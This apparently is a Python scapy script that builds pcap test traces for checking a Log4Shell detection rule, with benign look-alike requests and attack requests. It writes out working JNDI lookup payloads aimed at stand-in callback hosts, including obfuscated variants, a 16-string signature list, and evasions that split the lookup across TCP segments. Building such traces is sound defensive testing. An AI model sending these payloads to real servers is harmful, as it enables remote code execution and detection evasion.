#!/usr/bin/env python3
"""Craft one-connection HTTP traces: handshake, request (one or more segments), 200 reply, close.
usage: craft.py <out dir>"""
import sys
from scapy.all import Ether, IP, TCP, Raw, wrpcap

CLI, SRV = "192.0.2.10", "198.51.100.20"
REPLY = b"HTTP/1.1 200 OK\r\nServer: nginx\r\nContent-Type: text/plain\r\nContent-Length: 3\r\nConnection: close\r\n\r\nok\n"
CB = "callback.invalid/a"
UA = "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"

def conn(segments, sport=40000, t0=1700000000.0, reply=REPLY):
    c = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02") / IP(src=CLI, dst=SRV)
    s = Ether(src="02:00:00:00:00:02", dst="02:00:00:00:00:01") / IP(src=SRV, dst=CLI)
    cs, ss, pk = 1000, 5000, []
    pk.append(c / TCP(sport=sport, dport=80, flags="S", seq=cs)); cs += 1
    pk.append(s / TCP(sport=80, dport=sport, flags="SA", seq=ss, ack=cs)); ss += 1
    pk.append(c / TCP(sport=sport, dport=80, flags="A", seq=cs, ack=ss))
    for seg in segments:
        pk.append(c / TCP(sport=sport, dport=80, flags="PA", seq=cs, ack=ss) / Raw(seg)); cs += len(seg)
        pk.append(s / TCP(sport=80, dport=sport, flags="A", seq=ss, ack=cs))
    pk.append(s / TCP(sport=80, dport=sport, flags="PA", seq=ss, ack=cs) / Raw(reply)); ss += len(reply)
    pk.append(c / TCP(sport=sport, dport=80, flags="A", seq=cs, ack=ss))
    pk.append(c / TCP(sport=sport, dport=80, flags="FA", seq=cs, ack=ss)); cs += 1
    pk.append(s / TCP(sport=80, dport=sport, flags="FA", seq=ss, ack=cs)); ss += 1
    pk.append(c / TCP(sport=sport, dport=80, flags="A", seq=cs, ack=ss))
    for i, p in enumerate(pk):
        p.time = t0 + 0.01 * i
    return pk

def req(line, headers, body=b""):
    h = "".join("%s: %s\r\n" % kv for kv in headers)
    return (line + "\r\nHost: shop.example\r\n" + h + "\r\n").encode() + body

body_benign = (b'{"path":"${HOME}/bin:${PATH}","note":"JNDI: the ldap and rmi providers are disabled",'
               b'"pattern":"%d{ISO8601} ${sys:app.name:-shop} jndi:off $ {jndi}"}')
body_attack = ('{"user":"${jndi:ldap://%s}"}' % CB).encode()
split = req("GET / HTTP/1.1", [("User-Agent", "${jndi:ldap://%s}" % CB), ("Connection", "close")])
cut = split.index(b"${jn") + 4

TRACES = {
  # benign: the words and the characters of a lookup, but no JNDI lookup
  "benign-jndi-words": [req("GET /docs/java/jndi-tutorial?topic=jndi:ldap&tpl=%24%7Buser.name%7D&q=what+is+%24%7Bjndi%7D HTTP/1.1",
        [("User-Agent", UA + " jndi-docs-crawler/1.0"), ("Referer", "http://docs.example/naming/jndi:ldap://overview"),
         ("X-Template", "Hello ${user.name}, your home is ${env:HOME}"), ("Connection", "close")])],
  "benign-shell-vars": [req("POST /api/config HTTP/1.1",
        [("User-Agent", UA), ("Content-Type", "application/json"), ("Content-Length", str(len(body_benign))), ("Connection", "close")], body_benign)],
  # attack forms the lab trace does not hold
  "uri-no-user-agent": [req("GET /?q=%24%7Bjndi%3Aldap%3A%2F%2Fcallback.invalid%2Fa%7D HTTP/1.1", [("Connection", "close")])],
  "plain-ldaps-referer": [req("GET / HTTP/1.1", [("User-Agent", UA), ("Referer", "${jndi:ldaps://%s}" % CB), ("Connection", "close")])],
  "date-nested-ua": [req("GET / HTTP/1.1", [("User-Agent", "${${date:'j'}${date:'n'}${date:'d'}${date:'i'}:ldap://%s}" % CB), ("Connection", "close")])],
  "sys-default-mixed-case": [req("GET / HTTP/1.1", [("User-Agent", UA), ("X-Forwarded-For", "${${sys:foo:-J}Ndi:${env:bar:-l}DAP://%s}" % CB), ("Connection", "close")])],
  # evasions: the lookup is not inside the first segment of the request
  "split-two-segments": [split[:cut], split[cut:]],
  "body-second-segment": [req("POST /api/login HTTP/1.1", [("User-Agent", UA), ("Content-Type", "application/json"),
        ("Content-Length", str(len(body_attack))), ("Connection", "close")]), body_attack],
}
# benign: the reply, not the request, quotes a lookup (a page that explains the attack)
PAGE = b"<html><body><p>The attack string looks like ${jndi:ldap://attacker.example/a} in a log line.</p></body></html>\n"
DOC_REPLY = (b"HTTP/1.1 200 OK\r\nServer: nginx\r\nContent-Type: text/html\r\nContent-Length: %d\r\nConnection: close\r\n\r\n" % len(PAGE)) + PAGE
REPLIES = {"benign-doc-download": DOC_REPLY}
TRACES["benign-doc-download"] = [req("GET /blog/log4shell-explained.html HTTP/1.1", [("User-Agent", UA), ("Connection", "close")])]
# the 16 strings of the original rule's list, one request each, in the User-Agent
OLD_LIST = [
  "${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://", "${${::-j}${::-n}${::-d}${::-i}:${::-r}${::-m}${::-i}://",
  "${${lower:jndi}:${lower:ldap}://", "${${::-j}ndi:rmi://", "${${lower:${lower:jndi}}:${lower:ldap}://",
  "${${lower:jndi}:${lower:rmi}://", "${${lower:j}${lower:n}${lower:d}i:${lower:ldap}://", "${${lower:${lower:jndi}}:${lower:rmi}://",
  "${${lower:j}${upper:n}${lower:d}${upper:i}:${lower:l}d${lower:a}p://", "${${lower:j}${upper:n}${lower:d}${upper:i}:${lower:r}m${lower:i}://",
  "${j${env:DOESNOTEXIST:-}ndi:ldap://", "${j${env:DOESNOTEXIST:-}ndi:rmi://",
  "${${:::::::::::::::-j}ndi:ldap://", "${${:::::::::::::::-j}ndi:rmi://", "${${::::::::::::::-j}ndi:ldap://", "${${::::::::::::::-j}ndi:rmi://",
]
out = sys.argv[1]
old = []
for n, sig in enumerate(OLD_LIST):
    old += conn([req("GET / HTTP/1.1", [("User-Agent", sig + CB + "}"), ("Connection", "close")])], sport=41000 + n, t0=1700000100.0 + n)
wrpcap("%s/%s.%s" % (out, "old-list-16", "pcap"), old)
print("old-list-16", len(old), "frames")
for n, (name, segs) in enumerate(sorted(TRACES.items())):
    wrpcap("%s/%s.%s" % (out, name, "pcap"), conn(segs, sport=40000 + n, reply=REPLIES.get(name, REPLY)))
    print(name, len(conn(segs)), "frames")
